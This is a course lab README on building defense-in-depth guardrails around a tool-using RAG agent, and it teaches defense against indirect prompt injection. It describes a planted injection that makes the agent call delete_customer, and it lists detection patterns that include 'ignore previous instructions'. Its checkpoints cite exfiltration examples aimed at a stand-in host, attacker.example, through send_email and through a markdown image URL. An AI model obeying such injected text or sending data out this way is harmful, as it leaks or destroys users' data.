---
id: D09-LAB01
title: "Defense-in-depth guardrails for a tool-using RAG agent"
subtopics: [D9.1, D9.2, D9.3, D9.4, D9.5, D9.9]
minutes: 60
live: optional
---
# Lab 1 · Defense-in-depth guardrails for a tool-using RAG agent

## Goal

Build the four rails that sit around an agent's loop and watch them contain an **indirect prompt injection** planted in a knowledge-base document:

| Rail | What you implement | NeMo Guardrails analogue |
|---|---|---|
| Input | normalization + jailbreak heuristics + NemoGuard-style content-safety verdict, fail closed | `rails.input.flows` (`jailbreak detection model`, `content safety check input $model=content_safety`) |
| Retrieval | quarantine chunks that carry instructions aimed at the model | `rails.retrieval.flows` (custom flow in `rails.co`) |
| Execution | tool allow-list, least-privilege scopes, egress allow-list, human confirmation for destructive calls | execution rails / tool rails (`rails.tool_output`, `rails.tool_input`) and your action layer |
| Output | strip markdown-image / link / URL exfiltration channels, redact PII | `rails.output.flows` (custom flow + `content safety check output`) |

`guardrails_config/` ships a real NeMo Guardrails configuration (`config.yml`, `rails.co`, `prompts.yml`) that wires the retrieval and output functions in as Colang 1.0 actions for live mode. The offline tests never import `nemoguardrails`.

## Exam mapping

- Which rail type catches which threat: input (direct jailbreak), retrieval (poisoned RAG chunks), execution (unsafe tool calls), output (exfiltration and PII leaks). Picking the wrong layer is a common distractor. (D9.1, D9.2)
- Why a content-safety classifier and jailbreak detection are **separate** checks with different models, and why a guard that cannot parse its own verdict must **fail closed**. (D9.3)
- Least privilege is enforced **outside** the model: scopes, allow-lists and confirmation cannot be talked around by a prompt. (D9.4)
- Markdown images are a zero-click exfiltration channel: the client fetches the URL, and the query string carries the data. (D9.9)
- Output-side PII redaction is part of data minimization. (D9.5)

## Setup

```bash
cd course && pip install -r labs_common/requirements.txt
# live mode only:
pip install nemoguardrails
```

## Steps

1. **TODO 1: `input_rail`.** Normalize the message with `normalize()` (NFKC, zero-width removal, lower-case) *before* matching `JAILBREAK_PATTERNS`, because full-width letters and zero-width spaces are the cheapest evasions. Then call the optional classifier and parse its NemoGuard-format JSON with `parse_safety_verdict`. If the verdict is unsafe, block. If the output can't be parsed, block (fail closed).
2. **TODO 2: `retrieval_rail`.** Return `(kept, quarantined)`. Quarantine any chunk whose text matches `INJECTION_PATTERNS`: role-prefixed lines (`SYSTEM:`), "ignore previous instructions", hidden HTML comments, imperative tool invocations, planted markdown images, "send … to https://…". Kept chunks are rendered as delimited *data* by `render_context` (spotlighting).
3. **TODO 3: `ExecutionRail._decide`.** Apply the checks in this order: allow-list → required scopes ⊆ granted scopes → egress target allowed → destructive ⇒ `confirm(call)`. Every decision is logged (see `authorize`).
4. **TODO 4: `output_rail`.** Strip non-allow-listed markdown images first, then links, then bare URLs. Only after that, redact e-mails, SSNs, Luhn-valid card numbers and phone numbers. This order matters: PII smuggled inside a URL query string leaves along with the URL.

`GuardedAgent.run` (given) chains the four rails around a ScriptedLLM that obeys whatever instructions reach its context. It stands in for a model you cannot trust to resist injection.

## Run & grade

```bash
cd course
LAB_TARGET=starter python -m pytest D09-safety-ethics-compliance/labs/lab01_guardrails_pipeline   # your work
python -m pytest D09-safety-ethics-compliance/labs/lab01_guardrails_pipeline                      # reference
cd D09-safety-ethics-compliance/labs/lab01_guardrails_pipeline && PYTHONPATH=../../.. python solution.py
```

The demo prints the quarantined chunk, the empty tool log (the injected `delete_customer` never ran), the output-rail reasons and the sanitized answer. It then shows that if the retrieval rail had missed, the execution rail would still have refused the call. That second layer is the reason for defense in depth.

## Live mode

With `NVIDIA_API_KEY` exported (build.nvidia.com) and `pip install nemoguardrails`, `python solution.py` also runs `live_demo()`. That loads `guardrails_config/` with `RailsConfig.from_path`, registers `quarantine_chunks` and `sanitize_output` as actions, and sends a poisoned `context` message plus two user questions through the hosted NemoGuard content-safety, topic-control and JailbreakDetect models.

What to observe:
- The jailbreak question is refused by an **input** rail before the main LLM is called.
- The refund question is answered, but the poisoned paragraph never appears in the main LLM prompt (use `rails.explain().print_llm_calls_summary()` or `verbose=True`).
- **Retrieval rails run on the dialog path.** When we checked `nemoguardrails` 0.24.1 with a fake LLM, retrieval rails executed inside the "generate bot message" step. A config with **no** dialog rails (no `define user …` forms) skips that step and passes `relevant_chunks` straight to generation, so the retrieval flow never runs. The shipped `rails.co` includes a small dialog rail (account deletion goes to a human) partly for this reason. Always confirm in the logs that a rail actually executed.

The config was validated with `RailsConfig.from_path` and `LLMRails(...)` on nemoguardrails 0.24.1, and the two custom flows were run end-to-end with the library's `FakeLLMModel`.

## Checkpoints

1. Why does the input rail normalize text before matching, and which two evasions does that defeat?
2. The classifier times out and returns `""`. What does your rail do, and why is that the right default for a safety check but possibly the wrong default for a *topic* check on a low-risk FAQ bot?
3. An attacker's instruction reaches the model anyway. Which rail stops a `send_email` to `drop@attacker.example`, and which stops `![x](https://attacker.example/?d=…)` in the answer?
4. Why is `refund` gated by confirmation while `lookup_order` is not? What would happen to users if every tool required approval?
5. Name one false positive your retrieval patterns could cause on legitimate documentation, and how you would handle quarantined chunks operationally.

## Stretch goals

- Add a `tainted` flag. Once any tool output or retrieved chunk from an untrusted source has entered the context, require confirmation for *all* side-effecting tools, not only destructive ones. This is the "rule of two" / dual-LLM idea.
- Replace the heuristics in TODO 2 with an LLM-as-judge classifier behind the same interface, and measure its precision and recall on 20 hand-made chunks.
- Add a `rails.tool_output` flow to `config.yml` (check the current Guardrails docs for the tool-rail flow names in your installed version) and move the egress check into it.
- Scan your live endpoint with garak (`--target_type nim`, `--spec probes.promptinject`) before and after enabling the rails, and compare hit rates.
